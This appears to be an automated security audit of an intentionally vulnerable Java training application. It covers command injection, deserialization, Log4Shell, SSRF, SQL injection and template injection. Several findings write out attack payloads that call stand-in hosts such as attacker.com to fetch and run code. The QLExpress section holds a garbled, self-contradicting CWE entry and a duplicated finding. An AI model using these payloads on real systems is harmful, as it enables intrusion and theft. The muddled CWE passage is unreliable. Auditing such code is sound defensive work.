
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI service exposed on default network interface
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The RMI remote object is exported and the registry is created on port 1099 without any authentication or access control, and no security manager / socket factory restricts who may connect. Any host that can reach port 1099 can invoke the remote object's methods and interact with the registry (lookup, bind, rebind, unbind). If this application runs on a JDK vulnerable to RMI endpoint deserialization attacks (CVE-2017-3241 era, or registry deserialization filters absent on older JDK 6/7/8 builds), an unauthenticated attacker can send crafted serialized objects to trigger remote code execution. Even on patched JDKs, an unauthenticated registry allows any network peer to bind/unbind entries in the registry (registry poisoning), potentially hijacking lookups for other clients. If the service is not intended to be network-reachable, it should bind to localhost and/or be protected by network-level access control and authentication.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via unvalidated `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a string that is passed to `sh -c`, so shell metacharacters are interpreted by the shell. An attacker sends `GET /codeinject?filepath=/tmp;cat /etc/passwd` (or `` `id` ``, `&& wget ...`, `| nc ...`) and achieves arbitrary remote command execution as the application user. The full command output is even returned in the HTTP response, making exploitation trivial and giving the attacker direct read access to sensitive files. This is unauthenticated RCE (the endpoint has no access control), the highest-impact outcome.

### [CRITICAL] OS Command Injection via attacker-controlled `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The `Host` request header is fully attacker-controlled and is concatenated into a `sh -c` command without any validation or sanitization. An attacker sends a request with header `Host: hacked.by;cat /etc/passwd` (or `; curl attacker.sh ` etc.), and the shell executes the injected command. Since any HTTP client can set the `Host` header (including via proxy/SSRF chains), this yields unauthenticated arbitrary command execution with output reflected back in the response.

### [LOW] Execution output of injected commands reflected to the client
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:31` (and `:48`, `:61`)
- **CWE**: CWE-807? — better: **CWE-200** (Exposure of Sensitive Information)
- **Evidence**:
```java
return WebUtils.convertStreamToString(process.getInputStream());
```
- **Explanation**: The raw stdout/stderr of the spawned process is returned directly in the HTTP response. While the command injection itself is the primary flaw, returning process output amplifies it: even without full RCE chaining, an attacker can read arbitrary readable files (`/codeinject?filepath=/tmp;cat /etc/passwd` returns their contents) and observe command results, enabling reconnaissance of credentials, configuration, and internal network details.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Arbitrary Origin reflection with credentials enabled (CORS misconfiguration)
- **File**: `src/main/java/org/joychou/controller/Cors.java:25-31`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The `Origin` request header is reflected verbatim into the `Access-Control-Allow-Origin` response header, combined with `Access-Control-Allow-Credentials: true`. Any attacker-controlled website can therefore make a victim's browser send an authenticated request (cookies included, `withCredentials=true`) to `/cors/vuln/origin` and read the response (which returns user data such as `LoginUtils`-style JSON in analogous endpoints). This defeats the Same-Origin Policy and enables cross-origin theft of authenticated user data.

### [MEDIUM] Wildcard `Access-Control-Allow-Origin` exposing data to any origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:33-38`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
@GetMapping("/vuln/setHeader")
public String vuls2(HttpServletResponse response) {
    response.setHeader("Access-Control-Allow-Origin", "*");
    return info;
}
```
- **Explanation**: The endpoint returns personal information (name, phone number) with `Access-Control-Allow-Origin: *`, allowing any website to read the response cross-origin via JavaScript. While the wildcard blocks credentialed requests, the response itself is readable by arbitrary origins without user interaction, leaking the PII in `info` to any attacker page.

### [MEDIUM] `@CrossOrigin` with default configuration permits any origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:41-45`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
@GetMapping("*")
@RequestMapping("/vuln/crossOrigin")
public String vuls3() {
    return info;
}
```
- **Explanation**: The mapping has no explicit `@CrossOrigin` origin restriction configured and relies on default/global CORS handling (the class comment marks it as a vulnerable example). With Spring's default `@CrossOrigin` behavior, all origins are permitted on this endpoint, so any site can read `info` (name and phone number) cross-origin. Additionally, combining `@GetMapping("*")` with `@RequestMapping("/vuln/crossOrigin")` produces an ambiguous path pattern, which can unintentionally widen the matched route.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java native deserialization of attacker-controlled cookie leads to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:48-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
in.close();
```
- **Explanation**: The endpoint `/deserialize/rememberMe/vuln` base64-decodes the `rememberMe` cookie and passes it directly to a default `ObjectInputStream.readObject()` with no class filtering. Any unauthenticated attacker (cookie values are fully attacker-controlled) can supply a serialized gadget chain (e.g., ysoserial `CommonsCollections5`, as the code's own comment demonstrates) to achieve remote code execution on the server. The class javadoc explicitly acknowledges this: "Deserialize RCE using Commons-Collections gadget."

### [CRITICAL] Jackson polymorphic deserialization via `enableDefaultTyping` on user input
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-93`
- **CWE**: CWE-502 (also CWE-184)
- **Evidence**:
```java
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
        mapper.writeValueAsString(obj);
    } catch (IOException e) {
        e.printStackTrace();
    }
}
```
- **Explanation**: `enableDefaultTyping()` with a base `Object.class` target allows JSON input to specify arbitrary class names instantiated during deserialization. An attacker controls the `payload` parameter of `/deserialize/jackson` and can provide `["class.name", {...}]` polymorphic type constructs to instantiate gadget classes present on the classpath (e.g., JNDI-based gadgets such as `JndiRealmFactory`, which the code comment itself shows) leading to remote code execution. The safe fix is to disable default typing or restrict it (`activateDefaultTyping` with `PolymorphicTypeValidator` allowing only known-safe types), never on raw user input bound to `Object`.

### [MEDIUM] Deserialization "protection" relies solely on a blacklist, which is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:75-78`
- **CWE**: CWE-697
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
in.close();
```
- **Explanation**: The "security" endpoint still deserializes fully attacker-controlled cookie data; the only defense is `AntObjectInputStream`, a class-name blacklist. Blacklists are inherently incomplete — new/less-known gadget chains (other libraries on the classpath, or bypasses of the specific denied classes) will not be blocked, still allowing deserialization-based RCE. Deserialize only trusted data or use an allowlist-based/look-ahead ObjectInputStream plus eliminating dangerous dependencies; do not treat the blacklist as a sufficient control for untrusted input.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson deserialization of user-controlled JSON (RCE via autotype)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    // 将post提交的string转换为json
    JSONObject ob = JSON.parseObject(params);
    return ob.get("name").toString();
}
```
- **Explanation**: The endpoint `/fastjson/deserialize` passes attacker-controlled POST body directly to `JSON.parseObject()` with no `ParserConfig.getGlobalInstance().setSafeMode(true)` / autotype deny-list hardening and no `Feature` restriction. Fastjson's `@type` auto-type feature instantiates arbitrary classes from the JSON input. Any unauthenticated attacker can POST a crafted payload (e.g. gadget classes such as `com.sun.rowset.JdbcRowSetImpl` for JNDI injection, `TemplatesImpl` bytecodes as demonstrated in the `main` method at line 32, or version-dependent gadgets like `BasicDataSource`/`JndiDataSourceFactory`) to achieve remote code execution on the server. The class's own `main` method contains a working `TemplatesImpl` RCE payload (`Runtime.getRuntime().exec("open -a Calculator")`), confirming the library in use is exploitable when `@type` resolution is enabled. Impact: full server compromise (RCE), unauthenticated.

### [MEDIUM] Embedded working deserialization exploit payload in source
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:32-33`
- **CWE**: CWE-489 (Active Debug Code) / CWE-502
- **Evidence**:
```java
// Open calc in mac
String payload = "{\"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\", \"_bytecodes\": [\"yv66vgAAADEAOAoAAwAiBwA2...\"] ...";
JSON.parseObject(payload, Feature.SupportNonPublicField);
```
- **Explanation**: A fully weaponized fastjson `TemplatesImpl` bytecode gadget that executes `Runtime.getRuntime().exec(...)` is shipped in production source. While the `main` method is not directly web-reachable, this payload serves as a ready-made exploit for the vulnerable `Deserialize` endpoint above (when the fastjson version supports `SupportNonPublicField` / autotype), and it leaks exploitation knowledge to anyone with source access. Combined with the vulnerable endpoint, it confirms exploitability of the deserialization RCE.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal in file upload allows arbitrary file write
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled (it comes from the multipart `filename` header) and is concatenated directly to the fixed upload directory without any sanitization or `getCanonicalPath()` containment check. A client can submit a filename such as `../../etc/cron.d/pwn` or `..\\..\\webapps\\app\\shell.jsp`, causing `Files.write` to create or overwrite a file at an arbitrary location writable by the application. Depending on the runtime user and deployment, this leads to overwriting configuration files, cron jobs, SSH keys, or dropping webshell files into a web-served directory, resulting in remote code execution.

### [MEDIUM] Path traversal in picture upload endpoint via original filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:92` (used at `:144`)
- **CWE**: CWE-22
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Although this endpoint validates the file suffix, MIME type, and image content, the destination path is still built from the unsanitized `getOriginalFilename()`. A filename such as `../../tmp/evil.jpg` or `..\\..\\some\\dir\\img.png` passes all three checks (suffix `.jpg`/`.png` is whitelisted, content is a real image) while directing the write outside `/tmp/`. An attacker can overwrite existing image files or write image-content files to arbitrary writable paths (e.g., overwriting assets consumed by other application components). Additionally, at line 90, `fileName.substring(fileName.lastIndexOf("."))` throws `StringIndexOutOfBoundsException` for a filename without a dot, and the suffix check is bypassed entirely if the attacker appends `/.` segments that alter the computed suffix versus the actual write location.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] JWT signature not verified when reading user identity from token
- **File**: `src/main/java/org/joychou/controller/Jwt.java:60`
- **CWE**: CWE-347
- **Evidence**:
```
    @GetMapping("/getName")
    public String getNickname(@CookieValue(COOKIE_NAME) String user_cookie) {
        String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
        return "Current jwt user is " + nickname;
    }
```
- **Explanation**: The attacker-controlled `USER_COOKIE` value is passed straight to `JwtUtils.getNicknameByJavaJwt`, which (as used in this project) performs `JWT.decode(token)` only — decoding the token **without verifying the HMAC signature**. An attacker therefore does not need the secret key: they can craft an arbitrary JWT (e.g. with `alg: none` or any signing key) containing the claim `username: "admin"`, set it as the `USER_COOKIE` cookie, and call `/jwt/getName`. The server will accept the forged token and return the identity of any user contained in the claim. Because this token is the application's authentication/identity primitive, this constitutes broken authentication and user impersonation (CWE-347 Improper Verification of Cryptographic Signature). Correct fix: use a `JWT.require(algorithm).build().verify(token)` call (or equivalent verified parsing) before trusting any claim from the token.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – Remote Code Execution via Log4j JNDI lookup injection
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The HTTP request parameter `token` is passed directly from user input into `logger.error()` without any sanitization. The code comment confirms the project targets a vulnerable Log4j version (the fix is described as "Update log4j to latest version", i.e., pre-2.17). Because the endpoint logs at `error` level (which is enabled by default per the comment), an attacker can send a request such as:

  `GET /log4j?token=${jndi:ldap://attacker.com/exploit}`

  Log4j performs message substitution and executes the JNDI lookup, fetching and loading an attacker-controlled object from the attacker's LDAP/RMI server, resulting in unauthenticated remote code execution (CVE-2021-44228). Since the endpoint is a public REST controller, this grants full server compromise. The same injection pattern also exists at line 26, though it is only reachable with local input. Remediation: upgrade Log4j-core to ≥ 2.17.1 and/or remove unsanitized user input from logged messages (`logger.error("token: {}", token)` alone is not sufficient on vulnerable versions; format-message lookups must be disabled, e.g., `log4j2.formatMsgNoLookups=true`).

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Arbitrary file read via path traversal in `/path_traversal/vul`
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27` (and `:43-45`)
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}

private String getImgBase64(String imgFile) throws IOException {
    ...
    File f = new File(imgFile);
    if (f.exists() && !f.isDirectory()) {
        byte[] data = Files.readAllBytes(Paths.get(imgFile));
        return new String(Base64.encodeBase64(data));
    }
```
- **Explanation**: The `filepath` request parameter is passed directly to `new File(imgFile)` and `Files.readAllBytes` with no validation, canonicalization, or base-directory restriction. An attacker sends `GET /path_traversal/vul?filepath=../../../../../etc/passwd` (or any absolute path such as `/etc/shadow`, `C:\Windows\win.ini`, or the application's own configuration files containing secrets) and receives the file contents Base64-encoded in the HTTP response. This results in unauthenticated arbitrary file disclosure on the server, which can lead to exposure of credentials, source code, and configuration secrets.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via attacker-controlled QLExpress expression evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:22-26`
- **CWE**: CWE-94 (Improper Control of Generation of Code) / CWE-95 (Eval Injection)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
System.out.println(express);
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint reads the raw request body and passes it directly to `runner.execute()` without any sandboxing, whitelisting, or input validation. QLExpress is a full scripting/expression engine that can invoke arbitrary Java classes and methods. As the in-source comment itself demonstrates, an attacker simply POSTs a payload such as:
```
url = 'http://attacker.com:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Hello').newInstance();
```
or more directly `Runtime.getRuntime().exec("...")`. This gives unauthenticated remote code execution on the application server, leading to full system compromise (data theft, lateral movement, persistence). The `System.out.println(express)` also logs attacker-controlled data, which enables log injection as a secondary issue, but the RCE is the critical impact.

### [MEDIUM] Sandboxed endpoint relies on globally mutable static configuration and only a method blacklist
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:36-38`
- **CWE**: CWE-478 (Missing Default Case in Switch... no —) use **CWE-1188** (Insecure Default Initialization of Resource) / more precisely CWE-16 config weakness → best fit: **CWE-770** (Allocation of Resources Without Limits) not applicable; use **CWE-1188**? The cleaner fit is **CWE-16** isn't a valid CWE-ID. Use **CWE-1230**? Simplest valid: **CWE-284** (Improper Access Control) not right. Use **CWE-1280**? No — pick **CWE-1188**.

### [MEDIUM] Sandbox in `/sec` depends on global static state and lacks a method whitelist
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:36-38`
- **CWE**: CWE-1188 (Insecure Default Initialization) / CWE-16-style insecure configuration
- **Evidence**:
```java
ExpressRunner runner = new ExpressRunner();
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
// Can only call java.lang.String#length()
QLExpressRunStrategy.addSecureMethod(String.class, "length");
```
- **Explanation**: `QLExpressRunStrategy` methods mutate **static global** state shared by the entire JVM. This means:
1. Whether `/vuln1` executes with the "forbid security risk methods" flag enabled depends entirely on whether some client happened to call `/sec` first — the sandbox for one endpoint can be silently toggled by hitting another endpoint, and toggled off by any code path that resets it.
2. `setForbidInvokeSecurityRiskMethods(true)` is a **blacklist** of known dangerous methods, not a full sandbox. Blacklists in expression engines are historically bypassable (e.g., via reflection chains, script-defined classes, or newly discovered gadget methods not on the default list), so attacker-controlled expressions in `/sec` may still achieve arbitrary method invocation. A secure design would create a per-request `ExpressRunner` with a strict whitelist and no reliance on global mutable flags.

## src/main/java/org/joychou/controller/Rce.java

This file contains multiple exploitable Remote Code Execution vulnerabilities. (Note: this appears to be an intentionally vulnerable test application; the findings below reflect the code as written.)

### [CRITICAL] OS Command Injection via `Runtime.exec` with user-controlled `cmd`
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec(String)`, which parses the string via the shell tokenizer. An attacker sends `GET /rce/runtime/exec?cmd=id` (or `cmd=cat /etc/passwd`, or any chained command) and gets the command output back in the HTTP response, giving unauthenticated arbitrary command execution on the server.

### [CRITICAL] OS Command Injection via `ProcessBuilder` with shell invocation
- **File**: `src/main/java/org/joychou/controller/Rce.java:68-70`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The user-supplied `cmd` parameter is executed via `/bin/sh -c <cmd>`, so shell metacharacters are fully interpreted (e.g. `?cmd=whoami;curl attacker.com/x|sh`). The endpoint returns the command output, enabling unauthenticated arbitrary command execution and data exfiltration.

### [CRITICAL] Remote Code Execution via Nashorn `eval` loading attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:97-100`
- **CWE**: CWE-95
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` request parameter is embedded into a `load("<url>")` script that is evaluated by the Nashorn JS engine, which has full Java access. An attacker hosts a JS payload (e.g. `var x=java.lang.Runtime.getRuntime().exec("...")`) and requests `/rce/jscmd?jsurl=http://attacker.com/evil.js`, achieving unauthenticated RCE. Additionally, the unescaped URL string allows injection of arbitrary JS code via `"` / `)` in the parameter, so even a benign-looking URL argument yields script injection.

### [CRITICAL] Unsafe YAML deserialization leading to RCE (no `SafeConstructor`)
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```java
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: SnakeYAML's default constructor instantiates arbitrary Java classes from YAML tags. An attacker sends `/rce/vuln/yarm?content=!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/payload.jar"]]]]` (artsploit/yaml-payload style gadget) to load an attacker-controlled JAR and execute arbitrary code — unauthenticated RCE.

### [CRITICAL] Arbitrary Groovy script execution from user input
- **File**: `src/main/java/org/joychou/controller/Rce.java:127-129`
- **CWE**: CWE-95
- **Evidence**:
```java
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` parameter is evaluated as Groovy code with full access to the JVM and OS (e.g. `?content="id".execute()` or `?content="rm -rf /".execute()`), giving unauthenticated arbitrary code/command execution.

### [LOW] Information disclosure: exceptions returned to the client
- **File**: `src/main/java/org/joychou/controller/Rce.java:53` and `src/main/java/org/joychou/controller/Rce.java:79`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    return e.toString();
}
```
- **Explanation**: Raw exception messages (class names, stack-adjacent details, internal paths) are returned directly in HTTP responses, leaking implementation details that aid attackers in tailoring exploits. Low severity relative to the RCEs above, but a concrete information-disclosure weakness.

Note: `/rce/sec/yarm` uses `SafeConstructor` and is not exploitable for deserialization RCE; the `main` method (line 134-136) is dead code not reachable via HTTP.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query executed by `Statement.executeQuery()`. An attacker can send `?username=' or '1'='1` to return all rows, or use `UNION SELECT`/stacked queries to extract or manipulate data from the `users` table (including password hashes returned directly in the HTTP response, per lines 70–74).

### [HIGH] Incorrect use of PreparedStatement — SQL injection persists despite PreparedStatement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149-153`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
...
ResultSet rs = st.executeQuery();
```
- **Explanation**: The user-supplied `username` is concatenated into the SQL string *before* it is passed to `prepareStatement`, and no `?` placeholder with `setString` is used. Preparing the statement provides no parameterization, so the classic injection `?username=joychou' or 'a'='a` bypasses the WHERE clause and dumps the table, defeating the intended mitigation.

### [CRITICAL] MyBatis SQL injection via `${}` in mapper query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: As documented in the comment (`select * from users where username = 'joychou' or '1'='1'`), the mapper interpolates the raw `username` parameter into the SQL (MyBatis `${}` instead of `#{}`). An attacker supplies `?username=joychou' or '1'='1` to return every user record (including password column, since `User` rows are serialized to the response), or crafts UNION/error-based payloads to extract arbitrary database contents.

### [HIGH] MyBatis LIKE-clause SQL injection
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The mapper builds `username like '%${username}%'` style SQL, breaking out of the LIKE string literal (`'%joychou' or '1'='1%'` per the comment). An attacker can append `or '1'='1` or UNION-based payloads to bypass the LIKE filter and exfiltrate arbitrary table data.

### [HIGH] SQL injection in ORDER BY clause (unvalidatable context)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The raw `sort` parameter is interpolated into the `ORDER BY` clause (e.g. `sort=id desc--` yields `order by id desc-- asc`). Since ORDER BY cannot be parameterized, an attacker can inject arbitrary SQL, use boolean/error-based extraction, or terminate the query with comments. The secure counterpart (`sec04`) shows the intended fix (whitelist via `SecurityUtil.sqlFilter`) that this endpoint lacks.

### [MEDIUM] Lack of authentication/authorization on sensitive SQLi endpoints
- **File**: `src/main/java/org/joychou/controller/SQLI.java:24-26`
- **CWE**: CWE-306
- **Evidence**:
```
@RestController
@RequestMapping("/sqli")
public class SQLI {
```
- **Explanation**: All endpoints in this controller are publicly reachable (no authentication annotations or filters evident), and several return full user records including the `password` column (lines 70–74, 156–160, and the MyBatis `List<User>` returns). An unauthenticated attacker can enumerate credentials via the injection points, compounding the SQL injection impact into direct credential disclosure.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF with arbitrary protocols including `file://` — local file disclosure
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` request parameter is passed directly to `HttpUtils.URLConnection` without any validation or SSRF hook. `URLConnection` supports the `file`, `ftp`, `jar`, and `netdoc` protocols in addition to http/https. An attacker can request `/ssrf/urlConnection/vuln?url=file:///etc/passwd` and have the server's local files returned in the HTTP response, or use `http://127.0.0.1:8080/...`, `http://169.254.169.254/...`, or internal network addresses to reach services that are not exposed externally. The endpoint is mapped to both GET and POST and requires no authentication, making it trivially exploitable.

### [CRITICAL] SSRF / arbitrary file read via `URL.openStream` in file-download endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-131`
- **CWE**: CWE-918
- **Evidence**:
```
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    URL u = new URL(url);
    ...
    inputStream = u.openStream(); // send request
    outputStream = response.getOutputStream();
```
- **Explanation**: The attacker-controlled `url` is used to construct a `URL` and opened directly with `openStream()`, with no protocol or destination validation. Because the response body is streamed back to the client, this is a full-read SSRF: `?url=file:///etc/passwd` reads local files, `?url=http://169.254.169.254/latest/meta-data/` steals cloud instance credentials, and internal network ports can be probed and their responses exfiltrated. As a secondary issue, the filename embedded in the `content-disposition` header (line 123-125) is derived from the attacker-supplied URL, allowing header manipulation depending on the container's handling of illegal characters.

### [HIGH] SSRF via unvalidated URLs in multiple HTTP-client endpoints
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The user-supplied `url` is fetched without any SSRF check. The same unvalidated pattern exists at lines 265-268 (`HttpAsyncClients`), 285-290 (`RestTemplate`), and 298-301 (`HttpUtil.get`). All of these clients follow redirects by default (except hutool/HttpSyncClients as noted in the code comments), so even deployments that add a per-request blocklist can be bypassed via an attacker-controlled redirect to an internal address. Impact: probing and accessing internal services, cloud metadata endpoints, and admin panels bound to localhost, with response bodies returned to the attacker. Note that `/ssrf/restTemplate/vuln1` (line 277-282) blocks redirects but is still directly vulnerable to SSRF against internal targets since no destination check is performed.

### [HIGH] DNS rebinding bypasses SSRF check in `/ssrf/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The code performs a check-then-use (TOCTOU) pattern: `checkSSRFWithoutRedirect` resolves the hostname and validates the first resolution, but `HttpUtil.get(url)` performs a second, independent DNS resolution when establishing the connection. Because the JVM's DNS caching is effectively disabled (negative TTL set to 0 here, and JVM positive caching can be circumvented by the attacker's authoritative DNS returning short TTLs), an attacker controlling a DNS server can return a benign external IP during the validation lookup and an internal IP (e.g., `127.0.0.1` or `169.254.169.254`) during the actual fetch. This defeats the SSRF protection and allows access to internal services/cloud metadata despite the "Dangerous url" guard.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution via Velocity.evaluate
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336 (Improper Neutralization of Special Elements Used in a Template Engine) / CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();
    ...
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The unauthenticated endpoint `GET /ssti/velocity` binds the request parameter `template` directly (no validation, sanitization, or sandboxing) and passes it as the template source to `Velocity.evaluate()`. Velocity templates can execute arbitrary Java reflection, so an attacker simply supplies a payload such as `#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("...")` to execute arbitrary operating-system commands on the server as the application's user. This is unauthenticated remote code execution — the highest impact class of vulnerability. As noted in the code's own comment, this is a design flaw in using `Velocity.evaluate` with attacker-controlled input, not a fixed library bug; the fix is to never pass user input as template source (use fixed templates with attacker data only supplied via the context).

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:24-28`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
